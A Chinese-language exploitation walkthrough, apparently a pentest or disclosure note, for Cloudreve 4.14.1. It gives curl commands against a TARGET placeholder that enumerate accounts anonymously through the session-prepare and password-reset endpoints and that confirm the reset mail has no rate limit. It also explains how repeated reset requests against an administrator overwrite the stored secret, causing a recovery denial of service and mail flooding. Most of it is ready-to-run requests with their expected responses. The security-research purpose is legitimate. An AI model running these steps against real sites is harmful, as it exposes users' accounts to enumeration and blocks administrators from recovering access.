# Cloudreve 4.14.1 匿名账号枚举 + 找回密码发码零限速（含 secret 覆盖型 DoS）

## 前置条件
- 目标：Cloudreve 4.x（实测 4.14.1），v4 API（/api/v4/*）。
- 无需任何凭据（匿名可达），无需 Cookie / Token / X-Cr-Client-Id。
- 站点开启找回密码且 forget_captcha 关闭（若开启则发码侧需验证码，只剩 /session/prepare 枚举）。
- SMTP 已配置（否则收不到邮件，发码成功回显仍可能为 code 0，注意甄别）。

## 步骤 1：配置/开关确认
```bash
curl -sS 'https://TARGET/api/v4/site/config/login'
# 关注 register_enabled / authn / forget_captcha
```

## 步骤 2：存在性预言机 —— GET /api/v4/session/prepare
```bash
# 存在
curl -sS 'https://TARGET/api/v4/session/prepare?email=known.user%40example.com'
# HTTP 200 {"code":0,"data":{"webauthn_enabled":false,"password_enabled":true},"msg":""}

# 不存在
curl -sS 'https://TARGET/api/v4/session/prepare?email=i6031_noexist_zz9%40invalid.test'
# HTTP 200 {"code":404,"msg":"User not found","correlation_id":"bc68ac87-..."}
```
判据：`code:0` = 账号存在，`code:404 + "User not found"` = 不存在。
副作用价值：data 里 `password_enabled` / `webauthn_enabled` 直接告诉你该账号用口令还是 Passkey 登录，
决定后续打 `/api/v4/session/token` 还是 WebAuthn 面。

## 步骤 3：发码侧枚举 + 验证 SMTP
```bash
curl -sS -X POST 'https://TARGET/api/v4/user/reset' \
  -H 'Content-Type: application/json' \
  -d '{"email":"known.user@example.com"}'
# HTTP 200 {"code":0,"msg":""}            (19 字节，且真实收到重置邮件)

curl -sS -X POST 'https://TARGET/api/v4/user/reset' \
  -H 'Content-Type: application/json' \
  -d '{"email":"i6031_noexist_zz9@invalid.test"}'
# HTTP 200 {"code":40021,"msg":"User not found"}   (93 字节)
```
邮箱比对为 `EmailEqualFold`（大小写不敏感），`User@X.com` 与 `user@x.com` 视为同一账号，
靠改大小写绕过去重/限速是无效的。

## 步骤 4：零限速 / 链接作废（低频验证 3 次即可）
```bash
for i in 1 2 3; do
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
    -X POST 'https://TARGET/api/v4/user/reset' \
    -H 'Content-Type: application/json' \
    -d '{"email":"known.user@example.com"}'
  sleep 2
done
# 期望：3 × "200 19"
```
判定：无 429、无 Captcha 挑战 ⇒ 发码零速率限制、零尝试计数。
机理（4.14.1 源码 `service/user/login.go`）：
```go
secret := util.RandStringRunesCrypto(32)              // 62 字符集，crypto/rand
kv.Set(fmt.Sprintf("user_reset_%d", u.ID), secret, 3600)  // 按 uid 单键，每次覆盖
```
同一 uid 反复发码会持续覆盖 KV 里的 secret，受害者收到的上一封邮件里的链接立即变为
`CodeTempLinkExpired`。对站点唯一管理员持续发码 ⇒ 管理员永远用不上最新一封以外的旧链接
⇒ 可恢复性 DoS + 定向邮件轰炸。

## 步骤 5：阴性对照 —— 重置端点无接管面
```bash
curl -sS -X PATCH 'https://TARGET/api/v4/user/reset/<任意hashid>' \
  -H 'Content-Type: application/json' \
  -d '{"password":"Zz123456!","secret":"WRONGSECRET0000"}'
# HTTP 200 {"code":40030,"msg":"Link is expired"}  (94 字节)
```
- 对「有 session 的 hashid」与「无待用 session 的 hashid」返回文案、长度、耗时（0.010–0.013s）一致
  ⇒ 无「是否已发码」区分。
- 无 429、无锁定，但 secret 空间 62^32 且按 uid 绑定 ⇒ 不可暴力接管。
- `40030` 是统一失败文案（密码不合法/无码/过期都一样），不要误判成可利用缺口。

## 源码定位（4.14.1）
- `routers/router.go:392-397`：发码路由仅挂 `CaptchaRequired(ForgotPasswordCaptchaEnabled)`，
  全仓 `routers/` 目录无任何 RateLimit 中间件。
- `service/user/login.go`：secret 生成 + `kv.Set("user_reset_%d", ...)` 覆盖写 + `kv.Get`
  比对失败与 key 不存在统一 `CodeTempLinkExpired(40030)`。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 发码要求验证码 | forget_captcha 打开，本链仅剩 `/session/prepare` 枚举 |
| 发码 code 0 但收不到信 | SMTP 未配置/发信失败被吞，只能做枚举 |
| 第 2 次起 429/418 | 前置 WAF 或反代对 /api/v4/* 整段限速，判据不成立 |
| 400 参数错误 | email 未 URL 编码（含 @），先 encode |
| PATCH 回 40030 就以为能接管 | 统一失败文案，防枚举设计，非绕过点 |

## 证据要点
- 存在/不存在：77B vs 91B（`/session/prepare`）、19B vs 93B（`/user/reset`）。
- 3 次连发全 19B、无 429；大小写变体同样 code 0。
- 3 个不同错 secret 全部 94B/40030，耗时一致。